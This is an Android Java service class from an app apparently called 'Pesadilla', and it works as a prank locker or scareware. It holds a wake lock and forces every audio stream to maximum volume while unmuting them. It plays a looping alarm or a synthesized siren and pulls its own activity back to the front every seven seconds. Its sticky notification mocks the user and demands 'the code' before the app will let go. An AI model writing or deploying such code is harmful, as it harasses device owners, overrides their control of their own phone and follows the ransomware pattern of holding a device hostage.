package com.venice.pesadilla;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.content.res.AssetFileDescriptor;
import android.media.AudioAttributes;
import android.media.AudioFormat;
import android.media.AudioManager;
import android.media.AudioTrack;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;

public class AlarmaService extends Service {

    public static boolean activo = false;
    private static final String CANAL_ID = "alarma";
    private static final int NOTIF_ID = 1;

    private AudioTrack track;
    private MediaPlayer player;
    private PowerManager.WakeLock wl;
    private final Handler h = new Handler(Looper.getMainLooper());
    private volatile boolean sonando = true;

    @Override
    public void onCreate() {
        super.onCreate();
        activo = true;

        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        wl = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "Pesadilla::cpu");
        wl.acquire();

        notificacion();
        maxVolumen();
        iniciarSonido();

        h.postDelayed(new Runnable() {
            @Override
            public void run() {
                Intent i = new Intent(AlarmaService.this, MainActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                        | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
                        | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                try {
                    startActivity(i);
                } catch (Exception ignored) {
                }
                h.postDelayed(this, 7000);
            }
        }, 7000);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        maxVolumen();
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void notificacion() {
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(
                    CANAL_ID, "Alarma", NotificationManager.IMPORTANCE_HIGH);
            ch.setSound(null, null);
            ch.setShowBadge(true);
            nm.createNotificationChannel(ch);
        }

        PendingIntent pi = PendingIntent.getActivity(this, 0,
                new Intent(this, MainActivity.class)
                        .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK),
                PendingIntent.FLAG_IMMUTABLE | PendingIntent.FLAG_UPDATE_CURRENT);

        Notification.Builder nb = Build.VERSION.SDK_INT >= 26
                ? new Notification.Builder(this, CANAL_ID)
                : new Notification.Builder(this);

        Notification n = nb
                .setContentTitle("JAJAJA QUE PENDEJO ESTAS")
                .setContentText("Escribe el codigo o aqui se queda")
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .setOngoing(true)
                .setContentIntent(pi)
                .build();

        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PLAYBACK);
        } else {
            startForeground(NOTIF_ID, n);
        }
    }

    private void maxVolumen() {
        AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (am == null) return;
        int[] streams = {
                AudioManager.STREAM_ALARM,
                AudioManager.STREAM_MUSIC,
                AudioManager.STREAM_RING,
                AudioManager.STREAM_NOTIFICATION,
                AudioManager.STREAM_SYSTEM,
                AudioManager.STREAM_VOICE_CALL,
                AudioManager.STREAM_DTMF
        };
        for (int s : streams) {
            try {
                am.setStreamVolume(s, am.getStreamMaxVolume(s), 0);
                am.adjustStreamVolume(s, AudioManager.ADJUST_UNMUTE, 0);
            } catch (Exception ignored) {
            }
        }
        try {
            am.setRingerMode(AudioManager.RINGER_MODE_NORMAL);
        } catch (Exception ignored) {
        }
    }

    private void iniciarSonido() {
        int id = getResources().getIdentifier("alarma", "raw", getPackageName());
        if (id != 0) {
            try {
                player = new MediaPlayer();
                player.setAudioAttributes(new AudioAttributes.Builder()
                        .setUsage(AudioAttributes.USAGE_ALARM)
                        .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                        .build());
                AssetFileDescriptor afd = getResources().openRawResourceFd(id);
                player.setDataSource(afd.getFileDescriptor(), afd.getStartOffset(), afd.getLength());
                afd.close();
                player.setLooping(true);
                player.setVolume(1f, 1f);
                player.prepare();
                player.start();
                return;
            } catch (Exception e) {
                player = null;
            }
        }
        iniciarSirena();
    }

    private void iniciarSirena() {
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                final int sr = 44100;
                int min = AudioTrack.getMinBufferSize(sr,
                        AudioFormat.CHANNEL_OUT_MONO, AudioFormat.ENCODING_PCM_16BIT);
                if (min <= 0) min = 8192;
                final int buf = Math.max(min * 4, 16384);

                try {
                    track = new AudioTrack(
                            new AudioAttributes.Builder()
                                    .setUsage(AudioAttributes.USAGE_ALARM)
                                    .setContentType(AudioAttributes.CONTENT_TYPE_SONIFICATION)
                                    .build(),
                            new AudioFormat.Builder()
                                    .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
                                    .setSampleRate(sr)
                                    .setChannelMask(AudioFormat.CHANNEL_OUT_MONO)
                                    .build(),
                            buf, AudioTrack.MODE_STREAM,
                            AudioManager.AUDIO_SESSION_ID_GENERATE);
                    track.setVolume(1f);
                    track.play();
                } catch (Exception e) {
                    return;
                }

                short[] datos = new short[buf / 2];
                double fase = 0;
                double f = 500;
                double dir = 6;

                while (sonando && track != null) {
                    for (int i = 0; i < datos.length; i++) {
                        f += dir;
                        if (f > 1500) { f = 1500; dir = -6; }
                        if (f < 500) { f = 500; dir = 6; }
                        fase += 2 * Math.PI * f / sr;
                        if (fase > 2 * Math.PI) fase -= 2 * Math.PI;
                        datos[i] = (short) (Math.sin(fase) >= 0 ? 32000 : -32000);
                    }
                    try {
                        track.write(datos, 0, datos.length);
                    } catch (Exception e) {
                        break;
                    }
                }
            }
        });
        t.setPriority(Thread.MAX_PRIORITY);
        t.start();
    }

    @Override
    public void onDestroy() {
        sonando = false;
        activo = false;
        h.removeCallbacksAndMessages(null);
        try {
            if (player != null) {
                player.stop();
                player.release();
            }
        } catch (Exception ignored) {
        }
        try {
            if (track != null) {
                track.stop();
                track.release();
            }
        } catch (Exception ignored) {
        }
        if (wl != null && wl.isHeld()) wl.release();
        super.onDestroy();
    }
}